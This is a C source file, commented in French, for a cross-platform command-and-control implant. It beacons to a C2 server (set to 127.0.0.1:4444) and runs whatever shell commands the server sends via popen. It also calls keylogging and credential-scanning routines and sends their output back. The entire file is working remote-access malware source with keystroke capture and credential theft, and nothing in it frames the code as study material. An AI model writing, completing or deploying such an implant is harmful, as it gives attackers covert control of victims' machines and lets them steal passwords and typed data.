#include <stdio.h>
#include <string.h>
#ifdef _WIN32
    #include <winsock2.h>
    #include <windows.h>
#else
    #include <sys/socket.h>
    #include <netinet/in.h>
    #include <arpa/inet.h>
    #include <unistd.h>
#endif
#include <stdlib.h>
#include "../include/keylog.h"
#include "../include/credscan.h"

int main()
{
    char agent_id[32];
    #ifdef _WIN32
        // sur Windows, getpid() n'existe pas — on utilise GetCurrentProcessId()
        snprintf(agent_id, sizeof(agent_id), "agent-%d", (int)GetCurrentProcessId());
    #else
        // sur Linux/macOS, getpid() retourne l'id du processus
        snprintf(agent_id, sizeof(agent_id), "agent-%d", getpid());
    #endif
   #ifdef _WIN32
    // initialisation obligatoire de Winsock sur Windows
    WSADATA wsa;
    WSAStartup(MAKEWORD(2, 2), &wsa);
    #endif

        // création du socket TCP
        int sock = socket(AF_INET, SOCK_STREAM, 0);
        if (sock == -1) { perror("socket"); return 1; }

        struct sockaddr_in server;
        server.sin_family = AF_INET;                        // protocole IPv4
        server.sin_addr.s_addr = inet_addr("127.0.0.1");    // IP du serveur C2
        server.sin_port = htons(4444);                      // port du serveur C2

        if (connect(sock, (struct sockaddr*)&server, sizeof(server)) == -1) {
            perror("connect");
    #ifdef _WIN32
            closesocket(sock); // fermeture socket Windows
    #else
            close(sock);       // fermeture socket Linux/macOS
    #endif
            return 1;
        }

    printf("[+] Connecté en tant que %s\n", agent_id);

    char buf[2048] = {0};
    char output[65536] = {0};
    char line[1024] = {0};

    while (1) {
        memset(buf, 0, sizeof(buf));
        snprintf(buf, sizeof(buf), "BEACON %s", agent_id);
        if (send(sock, buf, strlen(buf), 0) == -1) break;

        memset(buf, 0, sizeof(buf));
        int n = recv(sock, buf, sizeof(buf) - 1, 0);
        if (n <= 0) break;
        buf[n] = '\0';

        if (strcmp(buf, "NONE") == 0) {
            #ifdef _WIN32
                Sleep(5000); // pause 5 secondes sur Windows (en millisecondes)
            #else
                sleep(5);    // pause 5 secondes sur Linux/macOS
            #endif
            continue;
        }

        memset(output, 0, sizeof(output));
        if (strncmp(buf, "KEYLOG", 6) == 0) {
            char *keys = start_keylog(10);
            snprintf(output, sizeof(output), "%s", keys ? keys : "[keylog failed]");
        } else if (strncmp(buf, "CREDSCAN", 8) == 0) {
            char *creds = scan_credentials();
            snprintf(output, sizeof(output), "%s", creds ? creds : "[credscan failed]");
        } else {
            FILE *fp = popen(buf, "r");
            if (fp == NULL) {
                snprintf(output, sizeof(output), "[!] Erreur execution\n");
            } else {
                size_t total = 0;
                while (fgets(line, sizeof(line), fp) != NULL) {
                    size_t len = strlen(line);
                    if (total + len < sizeof(output) - 1) {
                        strcat(output, line);
                        total += len;
                    }
                }
                pclose(fp);
            }
        }

        char result_msg[65536 + 128] = {0};
        snprintf(result_msg, sizeof(result_msg), "RESULT %s %s", agent_id, output);
        send(sock, result_msg, strlen(result_msg), 0);

        #ifdef _WIN32
            Sleep(5000); // pause 5 secondes sur Windows (en millisecondes)
        #else
            sleep(5);    // pause 5 secondes sur Linux/macOS
        #endif
    }

    #ifdef _WIN32
        closesocket(sock); // fermeture socket Windows
        WSACleanup();      // nettoyage Winsock
    #else
        close(sock);       // fermeture socket Linux/macOS
    #endif    
    return 0;
}